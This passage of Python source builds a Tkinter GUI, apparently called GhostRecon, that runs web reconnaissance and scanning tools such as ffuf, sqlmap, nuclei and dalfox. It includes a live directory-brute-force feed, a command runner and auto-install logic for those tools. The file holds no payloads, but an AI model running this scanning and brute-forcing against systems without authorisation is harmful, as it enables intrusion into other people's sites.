        self.dirbust_tree["yscrollcommand"] = tsb.set
        self.dirbust_tree.bind("<Double-1>", self._copy_dirbust_url)
        paned.add(res, weight=1)

        # Live feed: every word tested, with its response code + size
        live = ttk.Frame(paned)
        live.rowconfigure(1, weight=1)
        live.columnconfigure(0, weight=1)
        self.live_status = ttk.Label(live, text="Live requests — idle")
        self.live_status.grid(row=0, column=0, columnspan=2, sticky="w")
        self.live_feed = tk.Text(live, wrap=tk.NONE, state="disabled", height=7,
                                 font=("Courier New", 10), relief=tk.FLAT, bd=0)
        self.live_feed.grid(row=1, column=0, sticky="nsew")
        fsb = ttk.Scrollbar(live, command=self.live_feed.yview)
        fsb.grid(row=1, column=1, sticky="ns")
        self.live_feed["yscrollcommand"] = fsb.set
        for tag, color in (("2xx", "#3fb950"), ("3xx", "#58a6ff"), ("4xx", "#8b949e"),
                           ("5xx", "#f85149"), ("err", "#d29922")):
            self.live_feed.tag_configure(tag, foreground=color)
        self.live_feed.tag_configure("hit", font=("Courier New", 10, "bold"))
        paned.add(live, weight=1)
        self._feed_q = queue.Queue()
        self._feed = {"tool": None}
        self.master.after(150, self._drain_feed)

        log = ttk.Frame(paned)
        log.rowconfigure(0, weight=1)
        log.columnconfigure(0, weight=1)
        text = tk.Text(log, wrap=tk.WORD, state="disabled", height=6,
                       font=("Courier New", 10), relief=tk.FLAT, bd=0)
        text.grid(row=0, column=0, sticky="nsew")
        lsb = ttk.Scrollbar(log, command=text.yview)
        lsb.grid(row=0, column=1, sticky="ns")
        text["yscrollcommand"] = lsb.set
        paned.add(log, weight=1)
        text._gr_output = True
        self.outputs["dir"] = text

    # Live feed plumbing: workers push into a queue, the Tk loop drains it in
    # batches (a fast scan can do hundreds of req/s -- one Tk call per line
    # would freeze the window).
    FEED_MAX_LINES = 500

    def _feed_begin(self, tool, target, total):
        self._feed = {"tool": tool, "target": target, "total": total, "tested": 0,
                      "hits": 0, "last": "", "t0": time.time(), "rate": 0.0,
                      "rt": time.time(), "rn": 0}

    def _feed_push(self, path, code, size, hit):
        f = self._feed
        f["tested"] += 1
        f["hits"] += hit
        f["last"] = f"{path} [{code}] {size}B"
        self._feed_q.put((path, code, size, hit))

    def _drain_feed(self):
        try:
            items = []
            while len(items) < 5000:
                items.append(self._feed_q.get_nowait())
        except queue.Empty:
            pass
        if items:
            fw = self.live_feed
            fw.config(state="normal")
            for path, code, size, hit in items[-self.FEED_MAX_LINES:]:
                c = str(code)
                tag = f"{c[0]}xx" if c[:1] in "2345" and c.isdigit() else "err"
                line = f"{path[:70]:<70} [{c:>3}] {str(size):>9} B"
                fw.insert(tk.END, line + ("   <-- HIT\n" if hit else "\n"),
                          (tag, "hit") if hit else (tag,))
            excess = int(fw.index("end-1c").split(".")[0]) - self.FEED_MAX_LINES
            if excess > 0:
                fw.delete("1.0", f"{excess + 1}.0")
            fw.see(tk.END)
            fw.config(state="disabled")
        f = self._feed
        if f.get("tool"):
            now = f.get("t_end") or time.time()
            if f.get("done") and not f.get("t_end"):
                f["t_end"] = now   # final figure = average over the whole run
                f["rate"] = f["tested"] / max(now - f["t0"], 0.001)
            if not f.get("done") and now - f["rt"] >= 1.0:   # req/s over the last ~second
                f["rate"] = (f["tested"] - f["rn"]) / (now - f["rt"])
                f["rt"], f["rn"] = now, f["tested"]
            total = f["total"]
            pct = f" ({100 * f['tested'] // total}%)" if total else ""
            el = int(now - f["t0"])
            self.live_status.config(text=(
                f"{'FINISHED  ' if f.get('done') else ''}{f['tool']} -> {f['target']}   tested {f['tested']}/{total or '?'}{pct}"
                f"   {f['rate']:.1f} req/s   hits {f['hits']}   {el // 60}:{el % 60:02d}"
                f"   last: {f['last']}"))
        self.master.after(150, self._drain_feed)

    @staticmethod
    def _count_words(path):
        try:
            with open(path, errors="replace") as fh:
                return sum(1 for ln in fh if ln.strip() and not ln.startswith("#"))
        except OSError:
            return 0

    def _load_live_urls(self):
        # Prefer httpx URLs (keep the real scheme); fall back to bare hosts.
        items = self.state.get("live_urls") or self.state.get("live_hosts")
        if not items:
            messagebox.showinfo("No data", "No live hosts available yet. Run Live Hosts first.")
            return
        self.dirbust_input.delete("1.0", tk.END)
        self.dirbust_input.insert("1.0", "\n".join(items))

    def _browse_wordlist(self, var):
        start = os.path.dirname(var.get()) if var.get() else "/usr/share"
        path = filedialog.askopenfilename(initialdir=start, title="Choose wordlist",
                                          filetypes=[("Text files", "*.txt"), ("All files", "*")])
        if path:
            var.set(path)

    @staticmethod
    def best_ffuf_wordlist():
        return next((p for p in FFUF_WORDLISTS if os.path.isfile(p)), None)

    def _apply_throttle_preset(self, _event=None):
        preset = THROTTLE_PRESETS.get(self.throttle_preset.get())
        if preset:
            threads, rate, jitter = preset
            self.db_threads.set(threads)
            self.db_rate.set(rate)
            self.db_jitter.set(jitter)

    def _throttle_custom(self):
        self.throttle_preset.set("Custom")

    def _sort_dirbust(self, col, reverse):
        tree = self.dirbust_tree
        rows = [(tree.set(k, col), k) for k in tree.get_children("")]

        def key(item):
            v = item[0]
            return (0, int(v), "") if v.isdigit() else (1, 0, v.lower())
        rows.sort(key=key, reverse=reverse)
        for i, (_, k) in enumerate(rows):
            tree.move(k, "", i)
        tree.heading(col, command=lambda: self._sort_dirbust(col, not reverse))

    def _copy_dirbust_url(self, _event):
        sel = self.dirbust_tree.selection()
        if sel:
            url = self.dirbust_tree.set(sel[0], "url")
            self.master.clipboard_clear()
            self.master.clipboard_append(url)
            self.update_status(f"Copied {url}")

    def _load_into(self, widget, state_key):
        items = self.state.get(state_key, [])
        if not items:
            messagebox.showinfo("No data", f"No {state_key} available yet. Run the earlier stage first.")
            return
        widget.delete("1.0", tk.END)
        widget.insert("1.0", "\n".join(items))

    # ------------------------------------------------------------------ #
    # Theming
    # ------------------------------------------------------------------ #
    def toggle_theme(self):
        self.theme_name = "light" if self.theme_name == "dark" else "dark"
        self.apply_theme()

    def apply_theme(self):
        t = THEMES[self.theme_name]
        try:
            self.style.theme_use("clam")
        except tk.TclError:
            pass
        self.master.configure(bg=t["bg"])
        self.style.configure(".", background=t["bg"], foreground=t["fg"])
        self.style.configure("TFrame", background=t["bg"])
        self.style.configure("TLabel", background=t["bg"], foreground=t["fg"])
        self.style.configure("TLabelframe", background=t["bg"], foreground=t["fg"])
        self.style.configure("TLabelframe.Label", background=t["bg"], foreground=t["fg"])
        self.style.configure("TButton", background=t["accent"], foreground="#ffffff")
        self.style.map("TButton", background=[("active", t["accent"]), ("disabled", t["tab_bg"])])

        self.style.configure("Advanced.TButton", background=t["bg"], foreground=t["fg"],
                             relief="flat", borderwidth=0, anchor="w", padding=(2, 3))
        self.style.map("Advanced.TButton", background=[("active", t["tab_bg"])],
                       foreground=[("active", t["tab_fg"])])

        self.style.configure("Tile.TButton", background=t["tab_bg"], foreground=t["fg"],
                             font=("Helvetica", 10, "bold"), justify="center",
                             anchor="center", padding=(2, 6))
        self.style.map("Tile.TButton", background=[("active", t["accent"])],
                       foreground=[("active", "#ffffff")])
        self.style.configure("Hint.TLabel", background=t["text_bg"], foreground="#888888")

        # Entry / Combobox: make field + typed text readable in both themes
        self.style.configure("TEntry", fieldbackground=t["text_bg"],
                             foreground=t["entry_fg"], insertcolor=t["entry_fg"])
        self.style.map("TEntry", fieldbackground=[("readonly", t["text_bg"])],
                       foreground=[("readonly", t["entry_fg"])])
        self.style.configure("TCombobox", fieldbackground=t["text_bg"],
                             background=t["text_bg"], foreground=t["entry_fg"],
                             arrowcolor=t["fg"])
        self.style.map("TCombobox",
                       fieldbackground=[("readonly", t["text_bg"])],
                       foreground=[("readonly", t["entry_fg"])],
                       selectbackground=[("readonly", t["text_bg"])],
                       selectforeground=[("readonly", t["entry_fg"])])
        self.master.option_add("*TCombobox*Listbox.background", t["text_bg"])
        self.master.option_add("*TCombobox*Listbox.foreground", t["entry_fg"])
        self.master.option_add("*TCombobox*Listbox.selectBackground", t["accent"])

        # Notebook tabs: clear selected vs unselected contrast
        self.style.configure("TNotebook", background=t["bg"], borderwidth=0)
        self.style.configure("TNotebook.Tab", background=t["tab_bg"],
                             foreground=t["tab_fg"], padding=[14, 7], borderwidth=1)
        self.style.map("TNotebook.Tab",
                       background=[("selected", t["accent"]), ("active", t["bg"])],
                       foreground=[("selected", "#ffffff"), ("active", t["fg"])])
        self.style.configure("TCheckbutton", background=t["bg"], foreground=t["fg"])
        self.style.map("TCheckbutton", background=[("active", t["bg"])])
        self.style.configure("TRadiobutton", background=t["bg"], foreground=t["fg"])
        self.style.map("TRadiobutton", background=[("active", t["bg"])])
        self.style.configure("TSpinbox", fieldbackground=t["text_bg"],
                             foreground=t["entry_fg"], arrowcolor=t["fg"])
        self.style.configure("Treeview", background=t["text_bg"], foreground=t["text_fg"],
                             fieldbackground=t["text_bg"], rowheight=20)
        self.style.map("Treeview", background=[("selected", t["accent"])],
                       foreground=[("selected", "#ffffff")])
        self.style.configure("Nav.Treeview", background=t["bg"], fieldbackground=t["bg"],
                             foreground=t["fg"], rowheight=22, borderwidth=0)
        self.style.configure("Treeview.Heading", background=t["tab_bg"], foreground=t["tab_fg"])
        self.style.map("Treeview.Heading", background=[("active", t["bg"])])
        extra_inputs = [getattr(self, a, None) for a in (
            "hosts_input", "vuln_input", "dirbust_input", "live_feed",
            "js_input", "takeover_input", "params_input", "bypass_input",
            "nikto_input", "api_input", "notes_text", "shots_input", "ro_output")]
        if hasattr(self, "notebook"):
            extra_inputs += [wdg for wdg in self._find_inputs(self.notebook)
                             if isinstance(wdg, tk.Text)]
        for widget in list(getattr(self, "outputs", {}).values()) + extra_inputs:
            if widget is not None:
                widget.configure(bg=t["text_bg"], fg=t["text_fg"],
                                 insertbackground=t["text_fg"])

    # ------------------------------------------------------------------ #
    # Thread-safe UI updates
    # ------------------------------------------------------------------ #
    def update_status(self, message):
        self.master.after(0, lambda: self.status_label.config(text=message))

    def append(self, widget, text):
        def _do():
            widget.config(state="normal")
            widget.insert(tk.END, text)
            widget.see(tk.END)
            widget.config(state="disabled")
        self.master.after(0, _do)

    def clear_active_output(self):
        if self.notebook.select() in ("Notes", "Checklist"):
            return   # never wipe notes from the generic Clear button
        w = self._active_widget()
        if w:
            w.config(state="normal")
            w.delete("1.0", tk.END)
            w.config(state="disabled")

    def clear_active_input(self):
        """Clear the primary target input box(es) on the visible page.
        Only widgets marked `_gr_input` are cleared, so option fields
        (spinboxes, tokens, flags) are left untouched."""
        if self.notebook.select() in ("Notes", "Checklist"):
            return
        for wdg in self._find_inputs(self.notebook.page()):
            try:
                if isinstance(wdg, tk.Text):
                    wdg.delete("1.0", tk.END)
                else:                      # tk/ttk Entry
                    wdg.delete(0, tk.END)
            except tk.TclError:
                pass

    def _find_inputs(self, widget):
        """All `_gr_input`-marked widgets under `widget`."""
        found = []
        for child in widget.winfo_children():
            if getattr(child, "_gr_input", False):
                found.append(child)
            found.extend(self._find_inputs(child))
        return found

    def _active_widget(self):
        """The output Text of the visible page, or None if it has none."""
        return self._find_output(self.notebook.page())

    def _find_output(self, widget):
        for child in widget.winfo_children():
            if isinstance(child, tk.Text) and getattr(child, "_gr_output", False):
                return child
            found = self._find_output(child)
            if found:
                return found
        return None

    def save_active_output(self):
        if self.notebook.select() == "Notes":
            return self._notes_export()
        if self.notebook.select() == "Checklist":
            return self._cl_export() if self.checklist else None
        w = self._active_widget()
        content = w.get("1.0", tk.END).strip() if w else ""
        if not content:
            messagebox.showinfo("Save", "No output to save.")
            return
        path = filedialog.asksaveasfilename(
            defaultextension=".txt",
            filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
        if path:
            with open(path, "w") as f:
                f.write(content)
            self.update_status(f"Saved to {path}")

    # ------------------------------------------------------------------ #
    # Run lifecycle
    # ------------------------------------------------------------------ #
    def _begin_run(self, output_widget):
        self.running = True
        self.stop_requested = False
        self.active_output = output_widget
        for b in self.run_buttons:
            b.config(state=tk.DISABLED)
        self.stop_button.config(state=tk.NORMAL)
        self.progress.start(12)

    def _end_run(self):
        def _do():
            self.running = False
            self.current_proc = None
            for b in self.run_buttons:
                b.config(state=tk.NORMAL)
            self.stop_button.config(state=tk.DISABLED)
            self.progress.stop()
            self._run_finished()
        self.master.after(0, _do)

    def stop_scan(self):
        self.stop_requested = True
        if self.current_proc and self.current_proc.poll() is None:
            try:
                self.current_proc.terminate()
                self.update_status("Scan stopped by user.")
            except Exception:
                pass

    def _launch(self, target_fn, output_widget, args=()):
        if self.running:
            messagebox.showinfo("Busy", "A scan is already running. Stop it first.")
            return
        advanced = getattr(self.notebook.page(), "_gr_advanced", None)
        if advanced:
            advanced.show(False)        # leave the room to the results
        self._run_started(target_fn)
        self._begin_run(output_widget)
        t = threading.Thread(target=self._wrap, args=(target_fn, args), daemon=True)
        t.start()

    def _wrap(self, fn, args):
        try:
            fn(*args)
        except Exception as e:
            self._runs[-1]["error"] = str(e)
            self.append(self.active_output, f"\n[!] Error: {e}\n")
            self.update_status(f"Error: {e}")
        finally:
            self._end_run()

    # ------------------------------------------------------------------ #
    # Output directory + streaming command runner
    # ------------------------------------------------------------------ #
    def _new_outdir(self, target):
        base = os.path.join(os.path.dirname(os.path.abspath(__file__)), "results")
        stamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        outdir = os.path.join(base, sanitize_for_path(target), stamp)
        os.makedirs(outdir, exist_ok=True)
        self.state["target"] = target
        self.state["outdir"] = outdir
        return outdir

    def run_stream(self, command, widget, shell=False, outfile=None, merge_stderr=True,
                   skip_blank=False, on_line=None, echo=True, idle_timeout=None):
        """Run a command, stream output live into `widget`, return list of stdout lines.

        merge_stderr=False routes stderr to /dev/null so a tool's progress bars or
        logs (amass writes these to stderr) don't pollute the captured names.
        idle_timeout=N kills the command after N seconds without any output
        (katana sometimes deadlocks: 0% CPU, no sockets, never exits).
        """
        shown = command if isinstance(command, str) else " ".join(command)
        if echo:
            self.append(widget, f"$ {shown}\n")
        lines = []
        try:
            self.current_proc = subprocess.Popen(
                command, shell=shell, stdout=subprocess.PIPE,
                stderr=(subprocess.STDOUT if merge_stderr else subprocess.DEVNULL),
                text=True, bufsize=1)
        except FileNotFoundError:
            self.append(widget, f"[!] Command not found: {shown}\n")
            return lines
        proc, last = self.current_proc, [time.monotonic()]
        if idle_timeout:
            def _watchdog():
                while proc.poll() is None:
                    if time.monotonic() - last[0] > idle_timeout:
                        proc.kill()   # first: logging from this thread can fail
                        try:
                            self.append(widget, f"[!] No output for {idle_timeout}s — "
                                                f"{shown.split()[0]} looks hung; stopped "
                                                "it (results so far are kept).\n")
                        except RuntimeError:
                            pass
                        return
                    time.sleep(2)
            threading.Thread(target=_watchdog, daemon=True).start()
        for line in self.current_proc.stdout:
            last[0] = time.monotonic()
            line = strip_ansi(line)
            if skip_blank and not line.strip():
                continue   # e.g. ffuf's leading \r becomes an empty line
            if on_line:    # caller handles display itself (live feed)
                on_line(line.rstrip("\n"))
                continue
            lines.append(line.rstrip("\n"))
            self.append(widget, line)
        self.current_proc.wait()
        if outfile and lines:
            try:
                with open(outfile, "w") as f:
                    f.write("\n".join(lines) + "\n")
            except Exception as e:
                self.append(widget, f"[!] Could not write {outfile}: {e}\n")
        return lines

    # ------------------------------------------------------------------ #
    # Dependencies
    # ------------------------------------------------------------------ #
    TOOLS = {
        "amass": "https://github.com/owasp-amass/amass",
        "subfinder": "https://github.com/projectdiscovery/subfinder",
        "subfaster": "https://github.com/melvinsh/subfaster",
        "curl": "https://curl.se",
        "httpx": "https://github.com/projectdiscovery/httpx",
        "gau": "https://github.com/lc/gau",
        "waybackurls": "https://github.com/tomnomnom/waybackurls",
        "katana": "https://github.com/projectdiscovery/katana",
        "gf": "https://github.com/tomnomnom/gf",
        "uro": "https://github.com/s0md3v/uro",
        "naabu": "https://github.com/projectdiscovery/naabu",
        "nmap": "https://nmap.org",
        "nuclei": "https://github.com/projectdiscovery/nuclei",
        "dirb": "https://dirb.sourceforge.net",
        "ffuf": "https://github.com/ffuf/ffuf",
        "dnsx": "https://github.com/projectdiscovery/dnsx",
        "subzy": "https://github.com/PentestPad/subzy",
        "arjun": "https://github.com/s0md3v/Arjun",
        "jsluice": "https://github.com/BishopFox/jsluice",
        "wpscan": "https://github.com/wpscanteam/wpscan",
        "nikto": "https://github.com/sullo/nikto",
        "js-beautify": "https://github.com/beautifier/js-beautify",
        "kr": "https://github.com/assetnote/kiterunner",
        "sqlmap": "https://github.com/sqlmapproject/sqlmap",
        "lfimap": "https://github.com/hansmach1ne/LFImap",
        "dalfox": "https://github.com/hahwul/dalfox",
        "corsy": "https://github.com/s0md3v/Corsy",
        "crlfuzz": "https://github.com/dwisiswant0/crlfuzz",
        "gitleaks": "https://github.com/gitleaks/gitleaks",
        "trufflehog": "https://github.com/trufflesecurity/trufflehog",
        "gowitness": "https://github.com/sensepost/gowitness",
        "strings": "https://www.gnu.org/software/binutils/",
    }

    # How to install each tool. "go"/"pip" entries run without sudo; "apt" needs sudo.
    INSTALL = {
        "subfinder": ("go", "go install -v github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest"),
        "subfaster": ("go", "go install -v github.com/melvinsh/subfaster/v2/cmd/subfaster@latest"),
        "httpx":     ("go", "go install -v github.com/projectdiscovery/httpx/cmd/httpx@latest"),
        "gau":       ("go", "go install github.com/lc/gau/v2/cmd/gau@latest"),
        "waybackurls": ("go", "go install github.com/tomnomnom/waybackurls@latest"),
        "katana":    ("go", "go install github.com/projectdiscovery/katana/cmd/katana@latest"),
        "gf":        ("go", "go install github.com/tomnomnom/gf@latest"),
        "naabu":     ("go", "go install github.com/projectdiscovery/naabu/v2/cmd/naabu@latest"),
        "nuclei":    ("go", "go install -v github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest"),
        "uro":       ("pip", "pipx install uro 2>/dev/null || pip3 install --user uro"),
        "amass":     ("apt", "sudo apt-get install -y amass"),
        "nmap":      ("apt", "sudo apt-get install -y nmap"),
        "curl":      ("apt", "sudo apt-get install -y curl"),
        "ffuf":      ("go", "go install github.com/ffuf/ffuf/v2@latest"),
        "dirb":      ("apt", "sudo apt-get install -y dirb"),
        "dnsx":      ("go", "go install -v github.com/projectdiscovery/dnsx/cmd/dnsx@latest"),
        "subzy":     ("go", "go install -v github.com/PentestPad/subzy@latest"),
        "jsluice":   ("go", "go install github.com/BishopFox/jsluice/cmd/jsluice@latest"),
        "arjun":     ("pip", "pipx install arjun 2>/dev/null || pip3 install --user arjun"),
        "wpscan":    ("apt", "sudo apt-get install -y wpscan"),
        "nikto":     ("apt", "sudo apt-get install -y nikto"),
        "js-beautify": ("pip", "pip3 install --user jsbeautifier"),
        "kr":        ("go", "go install github.com/assetnote/kiterunner/cmd/kr@latest"),
        "sqlmap":    ("apt", "sudo apt-get install -y sqlmap"),
        "lfimap":    ("pip", "pipx install lfimap 2>/dev/null || pip3 install --user lfimap"),
        "dalfox":    ("go", "go install github.com/hahwul/dalfox/v2@latest"),
        "crlfuzz":   ("go", "go install github.com/dwisiswant0/crlfuzz/cmd/crlfuzz@latest"),
        "gitleaks":  ("go", "go install github.com/zricethezav/gitleaks/v8@latest"),
        "gowitness": ("go", "go install github.com/sensepost/gowitness@latest"),
        "strings":   ("apt", "sudo apt-get install -y binutils"),
        # Python git-clone tools: clone into a shared dir + venv, then drop a
        # PATH wrapper in ~/.local/bin so `which` finds them.
        "corsy":     ("pip", GR_PYTOOL_INSTALL.format(
                        repo="https://github.com/s0md3v/Corsy", name="Corsy",
                        deps="requests", cmd="corsy", entry="Corsy/corsy.py")),
        # trufflehog can't `go install` (replace directives); fetch the release binary.
        "trufflehog": ("pip", GR_TRUFFLEHOG_INSTALL),
    }
    # Tools that are optional enhancers: never block a stage, just improve it.
    OPTIONAL_TOOLS = {"jsluice", "subzy", "x8", "js-beautify", "kr", "amass"}

    def has_tool(self, name):
        # httpx is special: the name collides with the Python httpx HTTP client.
        # Only count ProjectDiscovery's httpx (the recon tool) as present.
        if name == "httpx":
            return self.pd_httpx_path() is not None
        return shutil.which(name) is not None

    _pd_httpx_cache = None  # None = unchecked, False = none found, str = path

    def pd_httpx_path(self):
        """Resolve ProjectDiscovery's httpx, skipping the Python httpx CLI shadow.
        Only a found path is cached: caching "not found" would keep httpx
        reported missing for the rest of the session after installing it."""
        if self._pd_httpx_cache:
            return self._pd_httpx_cache
        candidates = [
            os.path.expanduser("~/go/bin/httpx"),
            os.path.expanduser("~/.local/bin/httpx"),
            "/usr/local/bin/httpx",
            shutil.which("httpx"),
        ]
        for path in candidates:
            if not path or not os.path.exists(path):
                continue
            try:
                r = subprocess.run([path, "-version"], capture_output=True,
                                   text=True, timeout=5)
                blob = (r.stdout + r.stderr).lower()
            except Exception:
                continue
            # Python httpx rejects -version ("no such option"); PD httpx prints a version.
            if "no such option" not in blob and "usage: httpx [options]" not in blob:
                self._pd_httpx_cache = path
                return path
        return None

    GF_PATTERNS_REPO = "https://github.com/1ndianl33t/Gf-Patterns.git"

    def gf_pattern_dir(self):
        # Mirrors gf's own lookup (main.go: getPatternDir) so we check the
        # exact directory it will read from, not just "~/.gf".
        cfg = os.path.expanduser("~/.config/gf")
        return cfg if os.path.isdir(cfg) else os.path.expanduser("~/.gf")

    def ensure_gf_patterns(self, widget):
        """gf installs with no patterns at all -- xss.json etc. must be fetched
        separately, or every `gf <pattern>` call matches nothing and the
        pipeline writes an empty (but valid) output file. Fetch them once."""
        patdir = self.gf_pattern_dir()
        if glob.glob(os.path.join(patdir, "*.json")):
            return True
        self.append(widget, f"[*] No gf patterns in {patdir} -- fetching a pattern set ...\n")
        os.makedirs(patdir, exist_ok=True)
        tmp = tempfile.mkdtemp(prefix="gf-patterns-")
        try:
            subprocess.run(
                ["git", "clone", "--depth", "1", self.GF_PATTERNS_REPO, tmp],
                check=True, capture_output=True, text=True, timeout=60)
            for f in glob.glob(os.path.join(tmp, "*.json")):
                shutil.copy(f, patdir)
        except Exception as e:
            self.append(widget,
                f"[!] Could not fetch gf patterns automatically ({e}).\n"
                f"    Install manually: git clone {self.GF_PATTERNS_REPO} {patdir}\n")
            return False
        finally:
            shutil.rmtree(tmp, ignore_errors=True)
        if glob.glob(os.path.join(patdir, "*.json")):
            self.append(widget, f"[+] gf patterns installed to {patdir}\n")
            return True
        self.append(widget, f"[!] Pattern fetch ran but {patdir} is still empty.\n")
        return False

    def require(self, widget, *tools):
        missing = [t for t in tools if not self.has_tool(t)]
        if missing:
            self.append(widget, f"[!] Missing tools: {', '.join(missing)} — skipping.\n")
            self.update_status(f"Missing: {', '.join(missing)}")
        return not missing

    def check_dependencies(self, initial=False):
        missing = {t: u for t, u in self.TOOLS.items() if not self.has_tool(t)}
        required = {t: u for t, u in missing.items() if t not in self.OPTIONAL_TOOLS}
        optional = sorted(t for t in missing if t in self.OPTIONAL_TOOLS)
        if not required:
            if not initial:
                messagebox.showinfo("Dependencies", "All tools found in PATH." + (
                    f"\n\nOptional, not installed: {', '.join(optional)}"
                    if optional else ""))
            self.update_status("All required dependencies present.")
            return
        msg = "Tools not found in PATH (modules needing them will be skipped):\n\n" + \
            "\n".join(f"• {t}  ({u})" for t, u in required.items())
        if optional:
            msg += f"\n\nOptional, not installed: {', '.join(optional)}"
        messagebox.showwarning("Missing Dependencies", msg)
        self.update_status(f"{len(required)} tool(s) missing.")

    @staticmethod
    def _ensure_user_bin_path():
        """Put ~/go/bin and ~/.local/bin on PATH. At startup they're only added
        if they already exist, so on a fresh box the first `go install` /
        `pipx install` creates them after the fact and the new tool would
        otherwise look "not found after install"."""
        for p in ("~/go/bin", "~/.local/bin"):
            p = os.path.expanduser(p)
            if os.path.isdir(p) and p not in os.environ.get("PATH", "").split(os.pathsep):
                os.environ["PATH"] = p + os.pathsep + os.environ.get("PATH", "")

    # ------------------------------------------------------------------ #
    # Settings: auto-install missing tools  (+ self-healing diagnostics)
    # ------------------------------------------------------------------ #
    # Named-on-PyPI tools we can fall back to installing in a dedicated venv
    # (console-script name) when the system blocks a plain pip/pipx install.
    PIP_PKG = {
        "lfimap":      ("lfimap",      ["lfimap"]),
        "uro":         ("uro",         ["uro"]),
        "arjun":       ("arjun",       ["arjun"]),
        "js-beautify": ("jsbeautifier", ["js-beautify"]),
    }
    GR_TOOLS_DIR = "~/.local/share/ghostrecon-tools"

    def _go_toolchain_cmd(self):
        """Shell that downloads the latest official Go into the GhostRecon tools
        dir. Used to self-heal 'go too old' / 'go not found' install failures
        without touching the system/apt Go."""
        grt = self.GR_TOOLS_DIR
        return (
            f'set -e; GRT="$(eval echo {grt})"; mkdir -p "$GRT"; '
            'ARCH=$(uname -m | sed "s/aarch64/arm64/;s/x86_64/amd64/;s/armv7l/armv6l/"); '
            'VER=$(curl -fsSL "https://go.dev/VERSION?m=text" | head -1); '
            'test -n "$VER" || { echo "could not resolve latest Go version"; exit 1; }; '
            'echo "downloading ${VER} (linux-${ARCH}) ..."; '
            'curl -fsSL -o /tmp/gr_go.tgz "https://go.dev/dl/${VER}.linux-${ARCH}.tar.gz"; '
            'rm -rf "$GRT/go"; tar -xzf /tmp/gr_go.tgz -C "$GRT"; rm -f /tmp/gr_go.tgz; '
            'echo "installed ${VER} to $GRT/go"'
        )

    def _venv_pip_cmd(self, pkgs, cmds):
        """Shell that installs PyPI packages into the shared GhostRecon venv and
        links their console scripts onto ~/.local/bin — the PEP 668 fallback."""
        links = "; ".join(
            'ln -sf "$GRT/.venv/bin/%s" "$HOME/.local/bin/%s"' % (c, c) for c in cmds)
        grt = self.GR_TOOLS_DIR
        return (
            f'GRT="$(eval echo {grt})"; mkdir -p "$HOME/.local/bin"; '
            'test -d "$GRT/.venv" || python3 -m venv "$GRT/.venv"; '
            '"$GRT/.venv/bin/pip" install -q --upgrade pip >/dev/null 2>&1 || true; '
            '"$GRT/.venv/bin/pip" install -q %s && { %s; }' % (pkgs, links)
        )

    def _go_bin_dir(self):
        return os.path.expanduser(self.GR_TOOLS_DIR + "/go/bin")

    def _diagnose_install(self, name, method, cmd, output):
        """Inspect a failed install's captured output and work out what the tool
        actually needs. Returns a remediation dict understood by the retry path:
            {why, pre, pre_go, cmd}
        where `pre` is an optional prerequisite shell step, `pre_go` flags that a
        fresh Go toolchain was placed and PATH must be updated, and `cmd` is the
        (possibly rewritten) install command to run on retry. `cmd=None` means the
        fix is manual (no auto-retry)."""
        low = (output or "").lower()

        # --- transient network failure (checked first: can hit any method) -- #
        if ('could not resolve host' in low or 'connection refused' in low
                or 'connection timed out' in low or 'temporary failure in name' in low
                or 'tls handshake timeout' in low or 'i/o timeout' in low
                or 'network is unreachable' in low):
            return {"why": "Looks like a network error. Fix: retry the same command.",
                    "pre": None, "pre_go": False, "cmd": cmd}

        # --- Go module needs a newer Go than is installed ------------------- #
        mver = re.search(r'requires go[ >=]*([0-9]+\.[0-9]+(?:\.[0-9]+)?)', low)
        if not mver:
            mver = re.search(r'go\.mod[^\n]*\bgo ([0-9]+\.[0-9]+)', low)
        go_old = bool(mver) or 'note: module requires go' in low or \
            'but go.mod requires go' in low or 'compile: version "go' in low or \
            'invalid go version' in low or 'go: updates to go.mod needed' in low
        if method == "go" and go_old and self.has_tool("go"):
            want = mver.group(1) if mver else "a newer"
            return {
                "why": (f"This module needs Go {want}, but the Go on PATH is older. "
                        "Fix: fetch the latest official Go toolchain into "
                        f"{self.GR_TOOLS_DIR}/go and retry the build with it."),
                "pre": self._go_toolchain_cmd(), "pre_go": True, "cmd": cmd,
            }

        # --- Go not installed at all ---------------------------------------- #
        if method == "go" and ('command not found' in low or 'go: not found' in low
                               or ': go: ' in low or not self.has_tool("go")):
            return {
                "why": ("The Go toolchain isn't installed. Fix: fetch the latest "
                        f"official Go into {self.GR_TOOLS_DIR}/go and retry."),
                "pre": self._go_toolchain_cmd(), "pre_go": True, "cmd": cmd,
            }

        # --- Python: PEP 668 externally-managed / pipx missing -------------- #
        pep668 = 'externally-managed-environment' in low or 'externally managed' in low
        pipx_missing = ('pipx: command not found' in low or 'pipx: not found' in low
                        or 'no module named pipx' in low or ': pipx:' in low)
        if method == "pip" and name in self.PIP_PKG:
            pkg, consoles = self.PIP_PKG[name]
            if pep668:
                why = ("This system blocks pip from installing into it (PEP 668 "
                       "'externally-managed-environment'). Fix: install "
                       f"{pkg} into a dedicated venv and link it onto your PATH.")
            elif pipx_missing:
                why = ("pipx isn't available, so the pipx path failed. Fix: install "
                       f"{pkg} into a dedicated venv and link it onto your PATH.")
            else:
                why = (f"The pip install of {pkg} failed. Fix: retry inside a "
                       "dedicated venv and link it onto your PATH.")
            return {"why": why, "pre": None, "pre_go": False,
                    "cmd": self._venv_pip_cmd(pkg, consoles)}

        # --- apt needs sudo / interactive ----------------------------------- #
        if method == "apt" and ('are you root' in low or 'permission denied' in low
                                or 'sudo: a password is required' in low
                                or 'could not open lock' in low):
            return {"why": ("This package installs via apt and needs root. Fix: run "
                            f"in a terminal:\n        {cmd}"),
                    "pre": None, "pre_go": False, "cmd": None}

        # --- unknown: still let the user re-run the same command ------------- #
        return {"why": "Install failed (see log). Retrying re-runs the same command.",
                "pre": None, "pre_go": False, "cmd": cmd}

    def open_install_dialog(self):
        win = tk.Toplevel(self.master)
        win.title("Install Missing Tools")
        win.geometry("720x560")
        t = THEMES[self.theme_name]
        win.configure(bg=t["bg"])

        ttk.Label(win, text="Select tools to install",
                  font=("Helvetica", 14, "bold")).pack(anchor="w", padx=12, pady=(12, 2))

        have_go = self.has_tool("go")
        note = "Go toolchain detected." if have_go else \
            ("ⓘ 'go' not found — GhostRecon will fetch the official Go toolchain "
             "automatically if you install a Go-based tool.")
        ttk.Label(win, text=note, wraplength=690).pack(anchor="w", padx=12, pady=(0, 8))

        list_frame = ttk.Frame(win)
        list_frame.pack(fill="x", padx=12)

        self._install_vars = {}
